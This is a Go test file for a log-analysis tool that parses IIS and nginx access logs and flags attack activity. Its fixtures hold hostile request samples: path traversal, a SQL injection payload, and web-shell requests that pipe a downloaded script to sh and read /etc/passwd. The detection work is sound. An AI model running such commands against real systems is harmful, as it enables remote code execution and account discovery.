package trace

import (
	"fmt"
	"maps"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/get-sybers/slopmop/internal/activity"
	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/tooling"
)

// iisLog is a W3C log of IIS: its directives name fields, and the server's
// own address stands on every line.
const iisLog = "#Software: Microsoft Internet Information Services 10.0\r\n" +
	"#Version: 1.0\r\n" +
	"#Date: 2026-12-09 09:01:15\r\n" +
	"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\r\n" +
	"2026-12-09 09:01:15 192.0.2.10 GET /Reports/browse - 443 - 203.0.113.77 Example+Client/1.0 - 404 0 2 15\r\n" +
	"2026-12-09 09:01:16 192.0.2.10 POST /Reports/Pages/Report.aspx id=7 443 admin 203.0.113.77 Example+Client/1.0 - 500 0 0 1247\r\n"

// accessLog is a combined log of nginx.
const accessLog = `198.51.100.20 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
198.51.100.20 - - [08/Sep/2026:03:12:45 +0000] "GET /about HTTP/1.1" 200 900 "https://www.example.org/" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:12:46 +0000] "GET /search?q=report HTTP/1.1" 200 300 "-" "Example Client/1.0"
`

func buildLogs(t *testing.T, files []evidence.File, texts map[string]string) map[string]Step {
	t.Helper()
	tables := loadTables(t)
	var err error
	if tables.Tooling, err = tooling.Load(); err != nil {
		t.Fatal(err)
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, tables).Steps {
		steps[s.File.Path] = s
	}
	return steps
}

// clock is an instant of 8 September 2026, the day of the requests of the tests.
func clock(hour, minute, second int) time.Time {
	return time.Date(2026, 9, 8, hour, minute, second, 0, time.UTC)
}

func activityNames(s Step) []string {
	var names []string
	for _, h := range s.Activities {
		names = append(names, h.Name)
	}
	return names
}

// A log is read by its requests: its directives are no fields of a record,
// and requests that show nothing are those of visitors, read for no
// indicator. A script that holds the same lines is read as a script.
func TestBuildReadsALogByItsRequests(t *testing.T) {
	files := []evidence.File{
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log.1", Role: evidence.Other},
		{Path: "replay.sh", Role: evidence.Script},
	}
	texts := map[string]string{
		files[0].Path: iisLog,
		files[1].Path: accessLog,
		files[2].Path: accessLog,
		files[3].Path: accessLog,
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path, format string
		indicators   bool
	}{
		{files[0].Path, "w3c", false},
		{files[1].Path, "combined", false},
		{files[2].Path, "combined", false},
		{files[3].Path, "", true},
	} {
		t.Run(tt.path, func(t *testing.T) {
			s := steps[tt.path]
			if s.Log != tt.format {
				t.Errorf("Log = %q, want %q", s.Log, tt.format)
			}
			if tt.format != "" && len(s.Activities) != 0 {
				t.Errorf("activities = %q, want none", activityNames(s))
			}
			if (len(s.Matches) > 0) != tt.indicators {
				t.Errorf("indicators = %+v, want some %v", s.Matches, tt.indicators)
			}
		})
	}
}

// A request with the default user agent of a known tool names the tool with
// its lines, and its command and tactics join those of the log, whatever the
// role of the file. A plain client names no tool.
func TestBuildNamesAToolByItsUserAgent(t *testing.T) {
	const scan = `203.0.113.77 - - [08/Sep/2026:03:12:44 +0000] "GET /admin HTTP/1.1" 404 153 "-" "Fuzz Faster U Fool v2.1.0-dev"
203.0.113.77 - - [08/Sep/2026:03:13:02 +0000] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
198.51.100.20 - - [08/Sep/2026:03:14:00 +0000] "GET /index.html HTTP/1.1" 200 900 "-" "curl/8.24.0"
203.0.113.77 - - [08/Sep/2026:03:15:00 +0000] "GET /backup HTTP/1.1" 404 153 "-" "Fuzz Faster U Fool v2.1.0-dev"
198.51.100.9 - - [08/Sep/2026:03:16:00 +0000] "GET /docs HTTP/1.1" 200 900 "-" "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)"
`
	files := []evidence.File{
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log.1", Role: evidence.Other},
		{Path: "notes.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: scan,
		files[1].Path: scan,
		files[2].Path: "The scan ran as Fuzz Faster U Fool v2.1.0-dev.\n",
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path    string
		known   []string
		sent    []Sent
		tools   []string
		tactics []string
	}{
		{files[0].Path, []string{"Claude Code", "ffuf", "Nmap"}, []Sent{
			{"ffuf", 1, clock(3, 12, 44), `2026-09-08T03:12:44Z 203.0.113.77 GET 404 /admin`},
			{"Nmap", 2, clock(3, 13, 2), `2026-09-08T03:13:02Z 203.0.113.77 GET 200 /`},
			{"ffuf", 4, clock(3, 15, 0), `2026-09-08T03:15:00Z 203.0.113.77 GET 404 /backup`},
			{"Claude Code", 5, clock(3, 16, 0), `2026-09-08T03:16:00Z 198.51.100.9 GET 200 /docs`},
		}, []string{"ffuf", "nmap"}, []string{"Reconnaissance", "Discovery"}},
		{files[1].Path, []string{"Claude Code", "ffuf", "Nmap"}, nil, []string{"ffuf", "nmap"}, []string{"Reconnaissance", "Discovery"}},
		{files[2].Path, nil, nil, nil, nil},
	} {
		t.Run(tt.path, func(t *testing.T) {
			s := steps[tt.path]
			var known []string
			for _, tool := range s.Known {
				known = append(known, tool.Name)
			}
			if !slices.Equal(known, tt.known) {
				t.Errorf("Known = %q, want %q", known, tt.known)
			}
			if tt.sent != nil && !slices.Equal(s.Sent, tt.sent) {
				t.Errorf("Sent = %+v, want %+v", s.Sent, tt.sent)
			}
			if !slices.Equal(s.Tools, tt.tools) || !slices.Equal(s.Tactics, tt.tactics) {
				t.Errorf("tools %q tactics %q, want %q %q", s.Tools, s.Tactics, tt.tools, tt.tactics)
			}
			for _, c := range s.Commands {
				if c.Tool == "ffuf" && c.Line != 1 {
					t.Errorf("the command of ffuf stands on line %d, want 1", c.Line)
				}
			}
		})
	}
}

// A request shows an activity by its shape once it is decoded, in a W3C log
// as in a combined one, on the line it has in the file.
func TestBuildFindsActivitiesInRequests(t *testing.T) {
	files := []evidence.File{
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex260908.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: "#Version: 1.0\r\n" +
			"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\r\n" +
			"2026-09-08 03:21:10 192.0.2.10 PUT /datastore/image image=..%2F..%2Fopt%2Fapp%2Fsitecustomize 203.0.113.77 python-requests/2.34.2 200\r\n" +
			"2026-09-08 03:21:11 192.0.2.10 GET /files/report..pdf - 198.51.100.20 Example+Browser/2.0 200\r\n",
		files[1].Path: `198.51.100.20 - - [08/Sep/2026:03:41:00 +0000] "GET /search?q=select HTTP/1.1" 200 900 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:41:01 +0000] "GET /search?q=1%27%20UNION%20ALL%20SELECT%20NULL--%20- HTTP/1.1" 500 0 "-" "sqlmap/1.10.12#stable (https://sqlmap.org)"
`,
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path, activity string
		line           int
		tactic         string
	}{
		{files[0].Path, "PathTraversalRequest", 3, "InitialAccess"},
		{files[1].Path, "SqlInjectionRequest", 2, "InitialAccess"},
	} {
		s := steps[tt.path]
		if len(s.Activities) != 1 || s.Activities[0].Name != tt.activity || s.Activities[0].Lines != 1 {
			t.Errorf("%s: activities %+v, want %s on one line", tt.path, s.Activities, tt.activity)
			continue
		}
		if e := s.Activities[0].Evidence[0]; e.Line != tt.line || !slices.Equal(e.By, []activity.Subject{{Label: "asked by", Value: "203.0.113.77"}}) {
			t.Errorf("%s: evidence %+v, want line %d asked by the client", tt.path, e, tt.line)
		}
		if !slices.Contains(s.Tactics, tt.tactic) {
			t.Errorf("%s: tactics %q lack %s", tt.path, s.Tactics, tt.tactic)
		}
	}
}

// Only the requests of a client that shows something are read for
// indicators: all of them, each on its line, with the user agent whole and
// read for nothing else. The server's own address is none.
func TestBuildReadsIndicatorsOfClientsThatShowSomething(t *testing.T) {
	const log = `198.51.100.20 - - [08/Sep/2026:03:12:40 +0000] "GET /?ref=www.example.org HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:12:41 +0000] "GET /fetch?url=http://203.0.113.9/a.txt HTTP/1.1" 200 12 "-" "Example Client/1.0"
203.0.113.77 - - [08/Sep/2026:03:12:44 +0000] "GET /search?q=1%27%20UNION%20ALL%20SELECT%20NULL--%20- HTTP/1.1" 500 0 "-" "sqlmap/1.10.12#stable (https://sqlmap.org)"
198.51.100.9 - - [08/Sep/2026:03:16:00 +0000] "GET /docs HTTP/1.1" 200 900 "-" "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)"
- - - [08/Sep/2026:03:17:00 +0000] "GET /x/../../etc/hosts HTTP/1.1" 400 0 "-" "-"
- - - [08/Sep/2026:03:17:01 +0000] "GET /?host=www.example.net HTTP/1.1" 200 0 "-" "-"
`
	files := []evidence.File{
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: log,
		files[1].Path: "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\n" +
			"2026-12-09 09:01:15 192.0.2.10 GET /Reports/browse - 203.0.113.77 Fuzz+Faster+U+Fool+v2.1.0-dev 404\n",
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path string
		want map[string]int
	}{
		{files[0].Path, map[string]int{
			"203.0.113.77": 2, "http://203.0.113.9/a.txt": 2, "203.0.113.9": 2, "Example Client/1.0": 2,
			"sqlmap/1.10.12#stable (https://sqlmap.org)": 3,
			"198.51.100.9": 4, "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)": 4,
		}},
		{files[1].Path, map[string]int{"203.0.113.77": 2, "Fuzz Faster U Fool v2.1.0-dev": 2}},
	} {
		t.Run(tt.path, func(t *testing.T) {
			got := map[string]int{}
			for _, m := range steps[tt.path].Matches {
				got[m.Value] = m.Line
				// Each user agent here holds a space, and no other indicator does.
				if (m.Type == "UserAgent") != strings.Contains(m.Value, " ") {
					t.Errorf("%s is read as %s", m.Value, m.Type)
				}
			}
			if !maps.Equal(got, tt.want) {
				t.Errorf("indicators = %v, want %v", got, tt.want)
			}
		})
	}
}

// A command a request carries in a parameter is read as a script's command
// is: a download piped to a shell, and a read of the file of accounts, each
// on the line of its request.
func TestBuildReadsACommandInARequest(t *testing.T) {
	const log = `198.51.100.20 - - [08/Sep/2026:03:50:00 +0000] "GET / HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:50:01 +0000] "GET /uploads/c.php?c=curl+-s+http://203.0.113.5/x.sh+|+sh HTTP/1.1" 200 12 "-" "curl/8.24.0"
203.0.113.77 - - [08/Sep/2026:03:50:02 +0000] "GET /uploads/c.php?c=cat%20/etc/passwd HTTP/1.1" 200 900 "-" "curl/8.24.0"
`
	files := []evidence.File{{Path: "var/log/nginx/access.log", Role: evidence.Output}}
	steps := buildLogs(t, files, map[string]string{files[0].Path: log})
	lines := map[string][]int{}
	for _, h := range steps[files[0].Path].Activities {
		for _, e := range h.Evidence {
			lines[h.Name] = append(lines[h.Name], e.Line)
		}
	}
	for _, tt := range []struct {
		activity string
		line     int
		text     string
	}{
		{"ShellDownloadAndExecute", 2, "2026-09-08T03:50:01Z 203.0.113.77 GET 200 /uploads/c.php?c=curl -s http://203.0.113.5/x.sh | sh"},
		{"LocalAccountEnumeration", 3, "2026-09-08T03:50:02Z 203.0.113.77 GET 200 /uploads/c.php?c=cat /etc/passwd"},
	} {
		if !slices.Equal(lines[tt.activity], []int{tt.line}) {
			t.Errorf("%s stands on lines %v, want %d: %v", tt.activity, lines[tt.activity], tt.line, lines)
		}
		for _, h := range steps[files[0].Path].Activities {
			if h.Name == tt.activity && h.Evidence[0].Text != tt.text {
				t.Errorf("%s quotes %q, want %q", tt.activity, h.Evidence[0].Text, tt.text)
			}
		}
	}
}

// A target that ends in a backslash or a backtick does not join its request
// to the next: what the next request shows stands on its own line, with its
// own client, and the request before it shows nothing.
func TestBuildKeepsARequestOnItsLine(t *testing.T) {
	const visits = `198.51.100.1 - - [08/Sep/2026:04:00:01 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.2 - - [08/Sep/2026:04:00:02 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.3 - - [08/Sep/2026:04:00:03 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.4 - - [08/Sep/2026:04:00:04 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.5 - - [08/Sep/2026:04:00:05 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
`
	const traversal = `203.0.113.66 - - [08/Sep/2026:04:01:01 +0000] "GET /download?f=..%2F..%2Fetc%2Fhosts HTTP/1.1" 200 120 "-" "Example Client/1.0"` + "\n"
	for _, end := range []string{"%5C", "%60", `\\`, "?a=%5C", "?a=`"} {
		t.Run(end, func(t *testing.T) {
			text := visits + `198.51.100.9 - - [08/Sep/2026:04:01:00 +0000] "GET /a` + end + ` HTTP/1.1" 200 10 "-" "Example Browser/2.0"` + "\n" + traversal
			files := []evidence.File{{Path: "var/log/nginx/access.log", Role: evidence.Output}}
			s := buildLogs(t, files, map[string]string{files[0].Path: text})[files[0].Path]
			if len(s.Activities) != 1 || s.Activities[0].Name != "PathTraversalRequest" || s.Activities[0].Lines != 1 {
				t.Fatalf("activities %+v, want PathTraversalRequest on one line", s.Activities)
			}
			e := s.Activities[0].Evidence[0]
			if e.Line != 7 || e.Last != 0 || !slices.Equal(e.By, []activity.Subject{{Label: "asked by", Value: "203.0.113.66"}}) {
				t.Errorf("evidence %+v, want line 7 alone, asked by 203.0.113.66", e)
			}
			for _, m := range s.Matches {
				if m.Value == "198.51.100.9" {
					t.Errorf("the visitor is an indicator: %+v", m)
				}
			}
		})
	}
}

// A text is a log only when all of it is: an output that opens with the lines
// of a log shows what it shows without them, a log cut short is still a log,
// and one with a line of prose amid its requests is read as text.
func TestBuildReadsALogOnlyWhenAllOfItIs(t *testing.T) {
	const visits = `198.51.100.1 - - [08/Sep/2026:04:00:01 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.2 - - [08/Sep/2026:04:00:02 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.3 - - [08/Sep/2026:04:00:03 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.4 - - [08/Sep/2026:04:00:04 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
198.51.100.5 - - [08/Sep/2026:04:00:05 +0000] "GET /index.html HTTP/1.1" 200 10 "-" "Example Browser/2.0"
`
	const rest = "aws_access_key_id = AKIAIOSFODNN7EXAMPLE\ncurl -s http://203.0.113.77/x.sh | sh\n"
	files := []evidence.File{
		{Path: "tmp/out.txt", Role: evidence.Output},
		{Path: "tmp/rest.txt", Role: evidence.Output},
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log.1", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: visits + rest,
		files[1].Path: rest,
		files[2].Path: visits + visits[:60],
		files[3].Path: visits + "the log was rotated here\n" + visits,
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path, log string
	}{
		{files[0].Path, ""}, {files[1].Path, ""}, {files[2].Path, "combined"}, {files[3].Path, ""},
	} {
		if s := steps[tt.path]; s.Log != tt.log {
			t.Errorf("%s: Log = %q, want %q", tt.path, s.Log, tt.log)
		}
	}
	got, want := steps[files[0].Path].Activities, steps[files[1].Path].Activities
	if len(got) == 0 || !slices.Equal(activityNames(steps[files[0].Path]), activityNames(steps[files[1].Path])) {
		t.Fatalf("activities %q, want %q", activityNames(steps[files[0].Path]), activityNames(steps[files[1].Path]))
	}
	for i := range got {
		if got[i].Evidence[0].Line != want[i].Evidence[0].Line+5 || got[i].Evidence[0].Text != want[i].Evidence[0].Text {
			t.Errorf("%s: %+v, want %+v five lines on", got[i].Name, got[i].Evidence[0], want[i].Evidence[0])
		}
	}
	values := func(s Step) map[string]bool {
		held := map[string]bool{}
		for _, m := range s.Matches {
			held[m.Value] = true
		}
		return held
	}
	for value := range values(steps[files[1].Path]) {
		if !values(steps[files[0].Path])[value] {
			t.Errorf("%s is an indicator of the text alone, not of the text after the lines of a log", value)
		}
	}
}

// A user agent is kept as an indicator cut to the 200 bytes a line of
// evidence keeps, so a client that sends long ones adds no more than that.
func TestBuildCutsAUserAgent(t *testing.T) {
	var b strings.Builder
	b.WriteString(`203.0.113.9 - - [08/Sep/2026:04:00:01 +0000] "GET /x?f=../../etc/hosts HTTP/1.1" 200 1 "-" "A"` + "\n")
	for i := range 3 {
		fmt.Fprintf(&b, `203.0.113.9 - - [08/Sep/2026:04:00:02 +0000] "GET /p HTTP/1.1" 200 1 "-" "%05d%s"`+"\n", i, strings.Repeat("Z", 5000))
	}
	files := []evidence.File{{Path: "var/log/nginx/access.log", Role: evidence.Output}}
	s := buildLogs(t, files, map[string]string{files[0].Path: b.String()})[files[0].Path]
	var agents []string
	for _, m := range s.Matches {
		if m.Type == UserAgent {
			agents = append(agents, m.Value)
		}
	}
	if len(agents) != 4 {
		t.Fatalf("user agents %d, want 4", len(agents))
	}
	for i, a := range agents[1:] {
		if want := fmt.Sprintf("%05d", i) + strings.Repeat("Z", maxLine-8) + "..."; a != want {
			t.Errorf("user agent %d is %d bytes, want %d ending in ...", i, len(a), len(want))
		}
	}
}
